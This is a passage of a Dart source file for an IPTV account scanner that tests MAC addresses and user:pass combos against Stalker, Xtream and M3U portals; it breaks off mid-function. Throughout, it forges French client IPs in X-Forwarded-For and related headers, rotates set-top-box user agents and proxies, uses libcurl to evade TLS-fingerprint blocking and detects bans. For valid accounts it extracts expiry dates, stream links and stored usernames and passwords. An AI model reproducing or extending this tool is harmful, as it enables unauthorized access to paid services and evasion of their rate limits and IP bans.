// ignore_for_file: avoid_print
import 'dart:convert';
import 'dart:io';
import 'dart:math';
import 'package:dio/dio.dart';
import 'package:dio/io.dart';
import 'package:crypto/crypto.dart';
import 'package:flutter_curl/flutter_curl.dart' hide Response;

/// Scanner MAG/Stalker + Xtream + M3U.
/// Méthode portée de Red_Bleu_PREMIUM_Duo_Scanner (Python) :
/// chemin de portail intelligent, rotation IP française + User-Agent,
/// retry/backoff sur codes transitoires, détection d'expiration
/// multi-endpoints, validation du flux réel (create_link) pour le MAG,
/// et test multi-modèles (MAG200, MAG250, MAG254, etc.) comme Proto Scanner.
class ScannerService {
  static const _magUserAgents = [
    "Mozilla/5.0 (Linux; Android 10; U) AppleWebKit/537.36 (KHTML, like Gecko) MAG200 stbapp ver: 2 rev: 250 Safari/537.36",
    "Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/537.36 (KHTML, like Gecko) MAG250 stbapp ver: 2 rev: 250 Safari/537.36",
    "Lavf/56.40.101",
    "Lavf/62.4.100",
    "VLC/3.0.21 LibVLC/3.0.21",
    "OTT Navigator/1.7.1.6 (Linux;Android 12; tgoevv) VLC/3.0.18 Vetinari LibVLC/3.0.18",
  ];

  static const _xtreamUserAgents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0 Mobile Safari/537.36",
    "IPTVSmartersPlayer/3.1.5 (Linux;Android 9)",
    "okhttp/4.9.3",
    "VLC/3.0.18 LibVLC/3.0.18",
  ];

  static const _frenchIpRanges = [
    [2, 8, 0, 0, 16], [2, 9, 0, 0, 17], [5, 48, 0, 0, 14], [31, 32, 0, 0, 13],
    [37, 160, 0, 0, 12], [62, 34, 0, 0, 15], [78, 192, 0, 0, 11], [80, 214, 0, 0, 17],
    [82, 64, 0, 0, 14], [83, 152, 0, 0, 13], [88, 120, 0, 0, 13], [89, 80, 0, 0, 12],
    [90, 0, 0, 0, 9], [91, 160, 0, 0, 12], [94, 238, 0, 0, 15], [109, 0, 0, 0, 11],
    [176, 128, 0, 0, 10], [193, 248, 0, 0, 14], [194, 158, 96, 0, 19], [213, 44, 0, 0, 16],
  ];

  static const _banCodes = {402, 403, 407, 429, 502, 503, 520};
  static const _retryCodes = {429, 500, 502, 503, 504, 520, 521, 522, 523, 524};
  static const _nullDates = {'', 'null', 'None', '0', 'false', '0000-00-00', '0000-00-00 00:00:00', '1970-01-01'};
  static const _expKeys = [
    'phone', 'exp_date', 'end_date', 'expires', 'expire', 'expiration',
    'expiry', 'exp', 'tariff_expired_date', 'expiration_date',
    'expire_date', 'validity', 'valid_till', 'end_time', 'subscription_end',
  ];

  int _slowCount = 0;
  final _rnd = Random();

  Dio _getDio(Map<String, String>? proxy) {
    final dio = Dio(BaseOptions(
      connectTimeout: const Duration(seconds: 10),
      receiveTimeout: const Duration(seconds: 10),
      responseType: ResponseType.plain,
      validateStatus: (status) => status != null && status < 600,
    ));

    dio.httpClientAdapter = IOHttpClientAdapter(
      createHttpClient: () {
        final client = HttpClient();
        client.badCertificateCallback = (cert, host, port) => true;
        if (proxy != null && proxy.containsKey('http')) {
          final pp = _parseProxy(proxy['http']);
          if (pp != null) {
            client.findProxy = (uri) => 'PROXY ${pp.host}:${pp.port}';
            // Proxy authentifie : on fournit les identifiants a HttpClient.
            if (pp.user != null && pp.pass != null) {
              client.addProxyCredentials(
                pp.host, pp.port, '',
                HttpClientBasicCredentials(pp.user!, pp.pass!),
              );
            }
          }
        }
        return client;
      },
    );
    return dio;
  }

  /// Analyse une ligne de proxy dans l'un des formats courants :
  ///   host:port
  ///   host:port:user:pass
  ///   user:pass@host:port
  ///   http(s)://...  (schema optionnel, ignore ici)
  ({String host, int port, String? user, String? pass})? _parseProxy(String? raw) {
    if (raw == null || raw.trim().isEmpty) return null;
    var p = raw.trim().replaceFirst(RegExp(r'^https?://'), '');

    String? user, pass;
    String hostPort;

    if (p.contains('@')) {
      // user:pass@host:port
      final at = p.split('@');
      final cred = at[0].split(':');
      if (cred.length >= 2) {
        user = cred[0];
        pass = cred.sublist(1).join(':');
      }
      hostPort = at.sublist(1).join('@');
    } else {
      final parts = p.split(':');
      if (parts.length >= 4) {
        // host:port:user:pass
        hostPort = '${parts[0]}:${parts[1]}';
        user = parts[2];
        pass = parts.sublist(3).join(':');
      } else {
        // host:port
        hostPort = p;
      }
    }

    final hp = hostPort.split(':');
    if (hp.length < 2) return null;
    final host = hp[0];
    final port = int.tryParse(hp[1]) ?? 0;
    if (host.isEmpty || port == 0) return null;
    return (host: host, port: port, user: user, pass: pass);
  }

  /// Construit l'URL de proxy attendue par flutter_curl
  /// (http://user:pass@host:port pour un proxy authentifie).
  String? _proxyUrlForCurl(String? raw) {
    final pp = _parseProxy(raw);
    if (pp == null) return null;
    if (pp.user != null && pp.pass != null) {
      final u = Uri.encodeComponent(pp.user!);
      final pw = Uri.encodeComponent(pp.pass!);
      return 'http://$u:$pw@${pp.host}:${pp.port}';
    }
    return 'http://${pp.host}:${pp.port}';
  }

  void _noteSlow(bool wasSlow) {
    if (wasSlow) {
      _slowCount = min(_slowCount + 1, 20);
    } else {
      _slowCount = max(_slowCount - 1, 0);
    }
  }

  int _adaptiveTimeout(int base) {
    if (_slowCount > 5) return max(base, 20);
    if (_slowCount > 2) return max(base, 17);
    return base;
  }

  String _randomUa(List<String> pool) => pool[_rnd.nextInt(pool.length)];

  String _randomFrenchIp() {
    final range = _frenchIpRanges[_rnd.nextInt(_frenchIpRanges.length)];
    final bits = range[4];
    final mask = bits == 0 ? 0 : (~((1 << (32 - bits)) - 1)) & 0xFFFFFFFF;
    var start = (range[0] << 24) | (range[1] << 16) | (range[2] << 8) | range[3];
    start = start & mask;
    final end = start | (~mask & 0xFFFFFFFF);
    final ipInt = start + _rnd.nextInt(max(1, end - start + 1));
    return "${(ipInt >> 24) & 255}.${(ipInt >> 16) & 255}.${(ipInt >> 8) & 255}.${ipInt & 255}";
  }

  Future<bool> isServerReachable(String url, {Map<String, String>? proxy}) async {
    final headers = {
      'User-Agent': _randomUa(_magUserAgents),
      'Accept': '*/*',
    };
    // 1) Test via flutter_curl (meme empreinte TLS libcurl que le scan reel),
    //    a travers le proxy si l'utilisateur en a un : beaucoup de portails
    //    IPTV refusent les connexions DIRECTES et ne repondent que via proxy.
    //    On considere le serveur joignable des qu'il renvoie un code HTTP > 0.
    print('[SHAMMA] reachable? test CURL -> $url (proxy=${proxy?['http']})');
    final (_, statusCode) = await _getWithCurl(url, headers, baseTimeout: 12, proxy: proxy);
    print('[SHAMMA] reachable? CURL status = $statusCode');
    if (statusCode != null && statusCode > 0) return true;

    // 2) Repli Dio (avec le meme proxy) au cas ou curl ne donne rien.
    try {
      final dio = _getDio(proxy);
      final response = await dio.get(url, options: Options(headers: headers));
      print('[SHAMMA] reachable? DIO status = ${response.statusCode}');
      return response.statusCode != null && response.statusCode! > 0;
    } catch (e) {
      print('[SHAMMA] reachable? DIO exception = $e');
      return false;
    }
  }

  Map<String, String> _generateIds(String mac) {
    final macClean = mac.toUpperCase().replaceAll('-', ':');
    final sn = md5.convert(utf8.encode(macClean)).toString().toUpperCase();
    final snCut = sn.substring(0, 13);
    final device1 = sha256.convert(utf8.encode(macClean)).toString().toUpperCase();
    final device2 = sha256.convert(utf8.encode(snCut)).toString().toUpperCase();
    final signature = sha256.convert(utf8.encode('$snCut+$macClean')).toString().toUpperCase();
    final adid = sha1.convert(utf8.encode(macClean)).toString().toUpperCase();

    return {
      'sn': sn, 'sn_cut': snCut, 'device1': device1, 'device2': device2,
      'signature': signature, 'adid': adid,
      'serial_cut': snCut, 'device_id': device1, 'device_id2': device2,
    };
  }

  bool _isValidStalkerMac(String mac) {
    if (mac.isEmpty) return false;
    final m = mac.toUpperCase().replaceAll('-', ':');
    const validPrefixes = ["00:1A:79:", "00:1B:79:", "00:1C:79:", "00:2A:79:"];
    return validPrefixes.any((p) => m.startsWith(p));
  }

  Map<String, String> _getMagHeaders(String hostEndpoint, String serv, String ua, String macDecode, String adid, String ip, String token) {
    final headers = {
      "Referer": hostEndpoint,
      "Host": serv,
      "User-Agent": ua,
      "Accept": "application/json,application/javascript,text/javascript,text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
      "Connection": "keep-alive",
      "Accept-Encoding": "gzip, deflate, identity",
      "Cookie": "mac=$macDecode; stb_lang=en; timezone=Europe/Paris; debug=1; adid=$adid",
      "Cache-Control": "no-store, no-cache, must-revalidate",
      "Pragma": "no-cache",
      "X-User-Agent": "Model: MAG250; Link: Ethernet,WiFi",
      "X-Forwarded-For": ip,
      "X-Real-IP": ip,
      "CF-Connecting-IP": ip,
      "X-Originating-IP": ip,
      "X-Forwarded-Host": hostEndpoint,
      "X-Forwarded-Proto": "https",
      "X-Requested-With": "XMLHttpRequest",
      "X-proxy-cache": "MISS",
      "Icy-MetaData": "1",
      "Upgrade-Insecure-Requests": "1",
      "DNT": "1"
    };
    if (token.isNotEmpty) headers["Authorization"] = "Bearer $token";
    return headers;
  }

  /// GET avec retry/backoff sur les codes transitoires (429/5xx) et timeout adaptatif.
  /// Utilise Dio pour les requêtes normales.
  Future<Response?> _getWithRetry(Dio dio, String url, Map<String, String> headers, {int baseTimeout = 10, int maxTry = 3}) async {
    for (var attempt = 0; attempt < maxTry; attempt++) {
      final t = Duration(seconds: _adaptiveTimeout(baseTimeout));
      dio.options.connectTimeout = t;
      dio.options.receiveTimeout = t;
      try {
        final resp = await dio.get(url, options: Options(headers: headers, followRedirects: true));
        if (resp.statusCode != null && _retryCodes.contains(resp.statusCode)) {
          _noteSlow(true);
          if (attempt < maxTry - 1) {
            await Future.delayed(const Duration(milliseconds: 400));
            continue;
          }
          return resp;
        }
        _noteSlow(false);
        return resp;
      } on DioException catch (e) {
        final transient = e.type == DioExceptionType.connectionTimeout ||
            e.type == DioExceptionType.receiveTimeout ||
            e.type == DioExceptionType.connectionError;
        _noteSlow(true);
        if (transient && attempt < maxTry - 1) {
          await Future.delayed(const Duration(milliseconds: 400));
          continue;
        }
        return null;
      } catch (_) {
        return null;
      }
    }
    return null;
  }

  // Client flutter_curl partagé (empreinte TLS libcurl = identique à Python/requests).
  // Initialisé une seule fois ; gère les requêtes concurrentes du scan.
  Client? _curlClient;
  Future<Client>? _curlInit;

  Future<Client> _getCurl() {
    if (_curlClient != null) return Future.value(_curlClient!);
    return _curlInit ??= () async {
      final c = Client(verifySSL: false);
      await c.init();
      _curlClient = c;
      return c;
    }();
  }

  /// GET pour le Handshake MAG via flutter_curl (empreinte TLS libcurl).
  /// C'est ce qui débloque les portails qui filtrent l'empreinte TLS de Dart.
  Future<(String?, int?)> _getWithCurl(String url, Map<String, String> headers,
      {int baseTimeout = 10, Map<String, String>? proxy}) async {
    try {
      final client = await _getCurl();
      final t = Duration(seconds: _adaptiveTimeout(baseTimeout));

      // Gere host:port, host:port:user:pass et user:pass@host:port.
      final proxyStr = _proxyUrlForCurl(proxy?['http']);

      // Timeout Dart DUR : flutter_curl n'applique pas toujours son timeout
      // interne (certains serveurs laissent la connexion ouverte), donc on
      // coupe nous-memes au-dela de la limite pour ne jamais rester bloque.
      final res = await client.send(Request(
        method: 'GET',
        url: url,
        headers: headers,
        timeout: t,
        connectTimeout: t,
        proxy: proxyStr,
      )).timeout(t + const Duration(seconds: 2));
      _noteSlow(false);
      return (res.text(), res.statusCode);
    } catch (_) {
      _noteSlow(true);
      return (null, null);
    }
  }

  /// Un combo au format MAC (xx:xx:xx:xx:xx:xx) → c'est forcément du MAG.
  bool _looksLikeMac(String combo) {
    final m = Uri.decodeComponent(combo.trim()).toUpperCase().replaceAll('-', ':');
    return RegExp(r'^([0-9A-F]{2}:){5}[0-9A-F]{2}$').hasMatch(m);
  }

  Future<Map<String, dynamic>> checkAccount(String server, String combo, String type, Map<String, String>? proxy) async {
    final c = combo.trim();

    // Détection automatique FIABLE basée sur le format du combo :
    // un MAC → MAG, sinon user:pass → Xtream (repli M3U en mode universal).
    String effectiveType = type;
    if (type == 'auto' || type == 'universal') {
      effectiveType = _looksLikeMac(c) ? 'mag' : 'xtream';
    }

    if (effectiveType == 'mag') {
      return await _checkMac(server, c, proxy);
    }

    final parts = c.split(':');
    if (parts.length < 2) return {'valid': false, 'responseCode': 'Format invalide'};
    final user = parts[0];
    final pass = parts.sublist(1).join(':');

    if (effectiveType == 'm3u') {
      return await _checkM3U(server, user, pass, proxy);
    }

    final xt = await _checkXtream(server, user, pass, proxy);
    // En mode universal : si Xtream échoue, on tente le M3U en secours.
    if (type == 'universal' && xt['valid'] != true) {
      final m3u = await _checkM3U(server, user, pass, proxy);
      if (m3u['valid'] == true) return m3u;
    }
    return xt;
  }

  /// Nettoie l'URL saisie : ajoute le schema, corrige la faute de frappe
  /// courante "portal php" (espace a la place du point) et supprime les
  /// espaces parasites qui genereraient des chemins "portal%20php" inutiles.
  String _sanitizeServer(String rawServer) {
    var raw = rawServer.trim();
    if (!raw.startsWith('http://') && !raw.startsWith('https://')) {
      raw = 'http://$raw';
    }
    raw = raw.replaceAll('%20', ' ');
    // "portal php" / "load php" -> "portal.php" / "load.php"
    raw = raw.replaceAll(RegExp(r'\s+php\b', caseSensitive: false), '.php');
    // Tout espace restant dans l'URL est une faute de frappe : on l'enleve.
    raw = raw.replaceAll(RegExp(r'\s+'), '');
    return raw;
  }

  Map<String, String> _normalizeMagPortal(String rawServer) {
    var raw = _sanitizeServer(rawServer);
    final parsed = Uri.parse(raw);
    final scheme = parsed.scheme.isEmpty ? 'http' : parsed.scheme;
    final isDefaultPort = (scheme == 'http' && parsed.port == 80) || (scheme == 'https' && parsed.port == 443);
    final netloc = (parsed.hasPort && !isDefaultPort) ? '${parsed.host}:${parsed.port}' : parsed.host;
    final portalBase = '$scheme://$netloc';

    final path = parsed.path;
    String hostEndpoint;
    if (path.isEmpty || path == '/') {
      hostEndpoint = '$portalBase/c/portal.php';
    } else if (path.endsWith('.php')) {
      hostEndpoint = '$portalBase$path';
    } else {
      hostEndpoint = '$portalBase${path.replaceAll(RegExp(r'/+$'), '')}/portal.php';
    }

    return {'hostEndpoint': hostEndpoint, 'portalBase': portalBase, 'serv': netloc};
  }

  /// Liste ordonnée de chemins de portail à tester pour le handshake.
  /// Beaucoup de panels servent le portail ailleurs que /c/portal.php
  /// (par ex. /portal.php ou /server/load.php). On essaie les variantes
  /// courantes jusqu'a obtenir un token.
  List<String> _magEndpointCandidates(String rawServer) {
    final portal = _normalizeMagPortal(rawServer);
    final primary = portal['hostEndpoint']!;
    final base = portal['portalBase']!;

    // Chemin de base fourni par l'utilisateur, sans le fichier .php ni les /
    final raw = _sanitizeServer(rawServer);
    final parsed = Uri.parse(raw);
    var cleanPath = parsed.path.replaceAll(RegExp(r'/+$'), '');
    if (cleanPath.endsWith('.php')) {
      final slash = cleanPath.lastIndexOf('/');
      cleanPath = slash > 0 ? cleanPath.substring(0, slash) : '';
    }

    final candidates = <String>[
      primary,
      if (cleanPath.isNotEmpty) '$base$cleanPath/portal.php',
      '$base/c/portal.php',
      '$base/portal.php',
      if (cleanPath.isNotEmpty) '$base$cleanPath/server/load.php',
      '$base/c/server/load.php',
      '$base/server/load.php',
      '$base/stalker_portal/server/load.php',
    ];

    // Si l'URL ne precise AUCUN port (donc port 80 par defaut), on tente
    // aussi les ports alternatifs les plus courants des portails FR/EU,
    // mais seulement APRES avoir essaye le port 80 (repli uniquement si 80
    // ne donne pas de token). On se limite aux 2 chemins les plus probables
    // par port pour ne pas exploser le nombre de requetes.
    final noExplicitPort = !parsed.hasPort && parsed.scheme == 'http';
    if (noExplicitPort) {
      const altPorts = [8080, 8000, 25461];
      final host = parsed.host;
      for (final port in altPorts) {
        final b = 'http://$host:$port';
        if (cleanPath.isNotEmpty) candidates.add('$b$cleanPath/portal.php');
        candidates.add('$b/c/portal.php');
        candidates.add('$b/portal.php');
      }
    }

    // Dédoublonne en gardant l'ordre
    final seen = <String>{};
    return candidates.where((c) => seen.add(c)).toList();
  }

  List<dynamic> _parseGenreList(dynamic data) {
    if (data is! Map) return [];
    final js = data['js'] ?? data;
    if (js is List) return js;
    if (js is Map) {
      for (final k in ['data', 'categories', 'results', 'items', 'list']) {
        if (js[k] is List) return js[k];
      }
    }
    return [];
  }

  List<String> _titlesFromList(List<dynamic> items) {
    final out = <String>[];
    for (final c in items) {
      if (c is! Map) continue;
      for (final f in ['title', 'category_name', 'name', 'genre_name', 'g_name']) {
        final v = (c[f] ?? '').toString().trim();
        if (v.isNotEmpty && v != 'null' && v != 'All' && v != '*') {
          out.add(v);
          break;
        }
      }
    }
    return out;
  }

  String? _extractExpiryFromJs(dynamic js) {
    if (js is! Map) return null;
    for (final k in _expKeys) {
      final v = (js[k] ?? '').toString().trim();
      if (v.isNotEmpty && !_nullDates.contains(v)) return v;
    }
    for (final sub in ['data', 'account', 'user', 'info']) {
      final sd = js[sub];
      if (sd is Map) {
        for (final k in _expKeys) {
          final v = (sd[k] ?? '').toString().trim();
          if (v.isNotEmpty && !_nullDates.contains(v)) return v;
        }
      }
    }
    return null;
  }

  Future<String?> _deepExtractExpiration(String hostEndpoint, Map<String, String> headers, Map<String, String>? proxy) async {
    final endpoints = [
      '$hostEndpoint?type=account_info&action=get_main_info&JsHttpRequest=1-xml',
      '$hostEndpoint?type=account_info&action=get_info&JsHttpRequest=1-xml',
      '$hostEndpoint?type=account_info&action=get_account_info&JsHttpRequest=1-xml',
      '$hostEndpoint?type=stb&action=get_profile&auth_second_step=1&hw_version_2=adece2bb1c34aa23affc14565c630e11f6e73ad1&JsHttpRequest=1-xml',
      '$hostEndpoint?type=account_info&action=get_main_info&phone=&JsHttpRequest=1-xml',
    ];
    for (final ep in endpoints) {
      try {
        // Meme transport curl que le handshake (ce serveur bloque Dio).
        final (body, st) = await _getWithCurl(ep, headers, proxy: proxy);
        if (st != 200 || body == null) continue;
        final text = body;
        try {
          final data = jsonDecode(body);
          final js = data is Map ? (data['js'] ?? data) : null;
          final v = _extractExpiryFromJs(js);
          if (v != null) return v;
        } catch (_) {}
        for (final k in _expKeys) {
          final m = RegExp('"$k"\\s*:\\s*"?([^",}\\]]+)"?').firstMatch(text);
          if (m != null) {
            final v = m.group(1)!.trim();
            if (v.isNotEmpty && !_nullDates.contains(v)) return v;
          }
        }
      } catch (_) {
        continue;
      }
    }
    return null;
  }

  bool _isExpiryPast(String expires) {
    final dt = _parseExpiryDate(expires);
    if (dt == null) return false;
    return dt.isBefore(DateTime.now());
  }

  DateTime? _parseExpiryDate(String raw) {
    final s = raw.split('(').first.trim();
    final ts = int.tryParse(s);
    if (ts != null && ts > 1000000000) {
      return DateTime.fromMillisecondsSinceEpoch(ts * 1000);
    }
    for (final fmt in [
      RegExp(r'^(\d{4})-(\d{2})-(\d{2})'),
      RegExp(r'^(\d{2})/(\d{2})/(\d{4})'),
    ]) {
      final m = fmt.firstMatch(s);
      if (m != null) {
        try {
          if (fmt.pattern.startsWith(r'^(\d{4})')) {
            return DateTime(int.parse(m.group(1)!), int.parse(m.group(2)!), int.parse(m.group(3)!));
          } else {
            return DateTime(int.parse(m.group(3)!), int.parse(m.group(2)!), int.parse(m.group(1)!));
          }
        } catch (_) {}
      }
    }
    return null;
  }

  // --- MAG SCANNER : TEST DE MULTIPLES MÉTHODES (UA + Modèle MAG + Curl) ---
  Future<Map<String, dynamic>> _checkMac(String server, String mac, Map<String, String>? proxy) async {
    // Tout passe par flutter_curl (handshake ET post-token) : beaucoup de
    // portails bloquent l'empreinte TLS de Dio, ce qui faisait echouer le
    // account_info apres un token pourtant valide (0 hit sur des MACs valides).
    final macDecode = Uri.decodeComponent(mac).toUpperCase().replaceAll('-', ':');

    if (!_isValidStalkerMac(macDecode)) {
      return {'valid': false, 'reason': 'MAC non-Stalker', 'responseCode': 'FAIL'};
    }

    final ids = _generateIds(macDecode);
    final portal = _normalizeMagPortal(server);
    var hostEndpoint = portal['hostEndpoint']!;
    final portalBase = portal['portalBase']!;
    final serv = portal['serv']!;
    final ip = _randomFrenchIp();
    final endpoints = _magEndpointCandidates(server);
    print('[SHAMMA] MAG $macDecode : ${endpoints.length} chemins a tester -> $endpoints');

    String? token;
    String? successMethod;
    String? successModel;

    final methods = [
      {'name': 'MAG200', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 2 rev: 250 Safari/533.3', 'model': 'MAG200'},
      {'name': 'MAG250', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG250 stbapp ver: 4 rev: 1612 Mobile Safari/533.3', 'model': 'MAG250'},
      {'name': 'MAG254', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG254 stbapp ver: 4 rev: 1412 Mobile Safari/533.3', 'model': 'MAG254'},
      {'name': 'MAG270', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG270 stbapp ver: 2 rev: 250 Safari/533.3', 'model': 'MAG270'},
      {'name': 'CF/Safari', 'ua': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.1 Safari/605.1.15', 'model': 'MAG250'},
      {'name': 'VLC', 'ua': 'VLC/3.0.21 LibVLC/3.0.21', 'model': 'MAG250'},
    ];

    // On essaie chaque chemin de portail candidat, et pour chacun les
    // differentes empreintes STB, jusqu'a obtenir un token.
    for (final endpoint in endpoints) {
      for (final method in methods) {
        final handshakeUrl = '$endpoint?type=stb&action=handshake&token=&prehash=0&JsHttpRequest=1-xml';
        final handshakeHeaders = _getMagHeaders(endpoint, serv, method['ua']!, macDecode, ids['adid']!, ip, '');

        try {
          // 🚀 ON UTILISE FLUTTER CURL POUR LE HANDSHAKE (empreinte TLS Python)
          final (body, statusCode) = await _getWithCurl(handshakeUrl, handshakeHeaders, proxy: proxy);
          print('[SHAMMA] handshake ${method['name']} @ $endpoint -> status $statusCode');

          // Mauvais chemin de portail : inutile d'essayer les autres UA, on
          // passe directement au candidat suivant.
          if (statusCode == 404) break;

          if (statusCode == 200 && body != null) {
            try {
              final data = jsonDecode(body);
              token = data['js']?['token']?.toString();
            } catch (_) {
              final match = RegExp(r'"token"\s*:\s*"([^"]+)"').firstMatch(body);
              if (match != null) token = match.group(1);
            }

            if (token != null && token != 'null' && token.isNotEmpty) {
              hostEndpoint = endpoint;
              successMethod = method['name'];
              successModel = method['model'];
              print('[SHAMMA] TOKEN OK via ${method['name']} @ $endpoint');
              break;
            }
          }
        } catch (_) {
          // Endpoint injoignable (port ferme / timeout) : inutile de tester
          // les autres empreintes dessus, on passe au candidat suivant.
          break;
        }
      }
      if (token != null && token != 'null' && token.isNotEmpty) break;
    }

    if (token == null || token == 'null' || successMethod == null || successModel == null) {
      print('[SHAMMA] AUCUN TOKEN pour $macDecode (tous les chemins ont echoue)');
      return {'valid': false, 'reason': 'Aucune méthode n\'a fonctionné (No Token)', 'responseCode': '404 (No Token)'};
    }

    final stbHeaders = _getMagHeaders(hostEndpoint, serv, 
        methods.firstWhere((m) => m['name'] == successMethod)['ua']!, 
        macDecode, ids['adid']!, ip, token);

    try {
      final accountUrl = '$hostEndpoint?type=account_info&action=get_main_info&JsHttpRequest=1-xml';
      final (accBody, accStatus) = await _getWithCurl(accountUrl, stbHeaders, proxy: proxy);
      print('[SHAMMA] account_info @ $hostEndpoint -> status $accStatus');

      if (accBody == null) {
        return {'valid': false, 'reason': 'Erreur réseau', 'responseCode': 'ERROR'};
      }
      if (_banCodes.contains(accStatus) || accBody.contains('Blocked')) {
        return {'valid': false, 'responseCode': 'BAN', 'reason': 'IP Blocked'};
      }

      dynamic accountJs;
      try {
        final data = jsonDecode(accBody);
        accountJs = data is Map ? (data['js'] ?? data) : null;
      } catch (_) {}

      if (accountJs is! Map) {
        return {'valid': false, 'reason': 'No account info', 'responseCode': '$accStatus (No Account)'};
      }

      String expires = _extractExpiryFromJs(accountJs) ?? 'Inconnu';
      if (expires == 'Inconnu') {
        expires = await _deepExtractExpiration(hostEndpoint, stbHeaders, proxy) ?? 'Inconnu';
      }

      if (expires != 'Inconnu' && _isExpiryPast(expires)) {
        return {'valid': false, 'reason': 'MAC expirée', 'responseCode': 'EXPIRED'};
      }

      int liveCount = 0;
      List<String> liveCats = [];
      String genreId = '3';
      for (final ep in [
        '$hostEndpoint?type=itv&action=get_genres&JsHttpRequest=1-xml',
        '$hostEndpoint?type=itv&action=get_all_channels&JsHttpRequest=1-xml',
        '$hostEndpoint?action=get_categories&type=itv&JsHttpRequest=1-xml',
        '$hostEndpoint?type=itv&action=get_categories&JsHttpRequest=1-xml',
      ]) {
        try {
          final (body, st) = await _getWithCurl(ep, stbHeaders, proxy: proxy);
          print('[SHAMMA] itv-genres @ $ep -> status $st body=${body != null ? (body.length > 200 ? body.substring(0, 200) : body) : null}');
          if (st != 200 || body == null) continue;
          final data = jsonDecode(body);
          final list = _parseGenreList(data).where((g) => g is Map && g['id'].toString() != '*' && g['id'].toString().isNotEmpty).toList();
          print('[SHAMMA] itv-genres @ $ep -> ${list.length} genres apres filtre');
          if (list.isEmpty) continue;
          liveCount = list.length;
          genreId = list.first['id'].toString();
          liveCats = _titlesFromList(list);
          break;
        } catch (e) {
          print('[SHAMMA] itv-genres @ $ep -> EXCEPTION $e');
          continue;
        }
      }

      Future<(int, List<String>)> fetchCategories(String urlType) async {
        for (final ep in [
          '$hostEndpoint?type=$urlType&action=get_categories&JsHttpRequest=1-xml',
          '$hostEndpoint?action=get_categories&type=$urlType&JsHttpRequest=1-xml',
        ]) {
          try {
            final (body, st) = await _getWithCurl(ep, stbHeaders, proxy: proxy);
            if (st != 200 || body == null) continue;
            final data = jsonDecode(body);
            final list = _parseGenreList(data).where((c) => c is Map && c['id'].toString() != '*' && c['id'].toString().isNotEmpty).toList();
            if (list.isEmpty) continue;
            return (list.length, _titlesFromList(list));
          } catch (_) {
            continue;
          }
        }
        return (0, <String>[]);
      }

      final (vodCount, vodCats) = await fetchCategories('vod');
      final (seriesCount, seriesCats) = await fetchCategories('series');

      print('[SHAMMA] $macDecode : live=$liveCount vod=$vodCount series=$seriesCount exp=$expires');
      if (liveCount == 0 && vodCount == 0 && seriesCount == 0) {
        print('[SHAMMA] $macDecode : token OK mais 0 contenu -> Compte vide');
        return {'valid': false, 'reason': 'Compte vide', 'responseCode': 'FAIL'};
      }
      print('[SHAMMA] $macDecode : >>> HIT <<< ($liveCount live / $vodCount vod / $seriesCount series)');

      String? idChaine;
      String? realCmd;
      try {
        final channelsUrl = '$hostEndpoint?type=itv&action=get_ordered_list&genre=$genreId&force_ch_link_check=&fav=0&sortby=number&hd=0&p=1&JsHttpRequest=1-xml';
        final (chBody, _) = await _getWithCurl(channelsUrl, stbHeaders, proxy: proxy);
        final chText = chBody ?? '';
        if (!chText.contains('localhost') && !chText.contains('AD_Puree') && chText.contains('"cmd":"')) {
          final m = RegExp(r'"cmd"\s*:\s*"([^"]+)"').firstMatch(chText);
          if (m != null) realCmd = m.group(1)!.replaceAll(r'\/', '/');
        } else {
          try {
            final chData = jsonDecode(chText);
            final jsNode = chData is Map ? chData['js'] : null;
            if (jsNode is Map && jsNode['data'] is List && (jsNode['data'] as List).isNotEmpty) {
              idChaine = jsNode['data'][0]['id'].toString();
            } else if (jsNode is List && jsNode.isNotEmpty) {
              idChaine = jsNode[0]['id'].toString();
            }
          } catch (_) {
            final m2 = RegExp(r'"id"\s*:\s*"?(\d+)"?').firstMatch(chText);
            if (m2 != null) idChaine = m2.group(1);
          }
        }
      } catch (_) {}

      if (realCmd == null && idChaine != null) {
        try {
          final createLinkUrl = '$hostEndpoint?type=itv&action=create_link&cmd=ffmpeg%20http://localhost/ch/${idChaine}_&series=&forced_storage=0&disable_ad=0&download=0&force_ch_link_check=0&JsHttpRequest=1-xml';
          final (linkBody, _) = await _getWithCurl(createLinkUrl, stbHeaders, proxy: proxy);
          final linkText = linkBody ?? '';
          try {
            final linkData = jsonDecode(linkText);
            final js = linkData is Map ? linkData['js'] : null;
            realCmd = (js is Map ? js['cmd']?.toString() : null) ?? '';
          } catch (_) {}
          if (realCmd == null || realCmd.isEmpty) {
            final m3 = RegExp(r'"cmd"\s*:\s*"([^"]+)"').firstMatch(linkText);
            if (m3 != null) realCmd = m3.group(1)!.replaceAll(r'\/', '/');
          }
        } catch (_) {}
      }

      final fluxUrl = (realCmd ?? '').replaceAll('ffmpeg ', '').replaceAll('ffmpeg', '').trim();
      String fluxStatus = 'N/A';
      if (fluxUrl.isNotEmpty) {
        try {
          final (_, fluxCode) = await _getWithCurl(fluxUrl, stbHeaders, proxy: proxy, baseTimeout: 8);
          fluxStatus = fluxCode != null ? '$fluxCode' : 'ERR';
        } catch (_) {
          fluxStatus = 'ERR';
        }
      }

      String? userVal;
      String? passVal;
      try {
        for (final uk in ['login', 'username', 'user', 'name']) {
          final v = (accountJs[uk] ?? '').toString().trim();
          if (v.isNotEmpty && v != 'null' && v != '0') { userVal = v; break; }
        }
        for (final pk in ['password', 'pass', 'passwd', 'pwd']) {
          final v = (accountJs[pk] ?? '').toString().trim();
          if (v.isNotEmpty && v != 'null' && v != '0') { passVal = v; break; }
        }
      } catch (_) {}

      String realUrl = '';
      if (fluxUrl.isNotEmpty) {
        try {
          final fu = Uri.parse(fluxUrl);
          if (fu.scheme.isNotEmpty && fu.host.isNotEmpty) {
